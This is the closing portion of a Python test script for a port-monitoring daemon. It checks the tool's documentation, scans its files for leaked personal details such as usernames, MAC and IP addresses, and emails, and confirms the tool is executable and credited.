    ok(len(told) > 10 and all(map(S.does_as_told, told)) and "32768 to 60999" in doc and "`TOLD`" in doc, f"what it says is asked about for each port is: {', '.join(told)}")
    ok("`*.damaged.2`" in doc, "and that a damaged file is never written over")
    keys = {"schema", "updated", "headline", "counts", "daemon", "watchers", "alerts", "recent", "settings_notes"}
    ok(any(keys <= set(x) for x in blocks), "it shows a whole state.json")
    ok(any(need <= set(x) for x in blocks), "and a whole event")

    # words too private to be listed here come from outside, as in scripts/check-personal.py; so does the name of whoever runs this
    try:
        me = pwd.getpwuid(ME).pw_name
    except KeyError:
        me = ""
    private = [w for w in (os.environ.get("NYX_PERSONAL_WORDS"), re.escape(me) if len(me) > 4 and me not in ("nyxus", "builder", "runner", "admin") else "") if w]

    def leaks(text):
        out = [m.group() for w in private for m in re.finditer(w, text, re.I)] + [m for m in re.findall(r"/home/(\w+)", text) if m != "user"] + re.findall(r"\b(?:[0-9a-f]{2}:){5}[0-9a-f]{2}\b", text, re.I)
        out += [ip for ip in re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", text) if ip.startswith("100.") or ip.split(".")[-1] not in "0 1 2 3 4 5 7 20 251 250 255 9 53".split()]
        return out + re.findall(r"\w+\.ts\.net|[\w.]+@(?:gmail|outlook|icloud)\.\w+", text)

    for p in MINE:
        ok(p.exists() and leaks(p.read_text()) == [], f"{p.name} is about nobody's computer in particular" + (f": {leaks(p.read_text())[:4]}" if p.exists() else " (missing)"))
    ok("JOSEPH ANTHONY - NYX-J5W-2026-ANTHONY-LOCKED" in source and os.access(TOOL, os.X_OK) and source.startswith("#!/usr/bin/python3 -IS\n"), "the tool carries its credit, and can be run")
finally:
    for p in SCRATCH.rglob("*"):
        if p.is_dir() and not p.is_symlink():
            p.chmod(0o700)
    shutil.rmtree(SCRATCH, ignore_errors=True)

print(f"\ntest_shield_daemon: {'PASS' if not bad else f'{bad} FAILED'}")
sys.exit(1 if bad else 0)
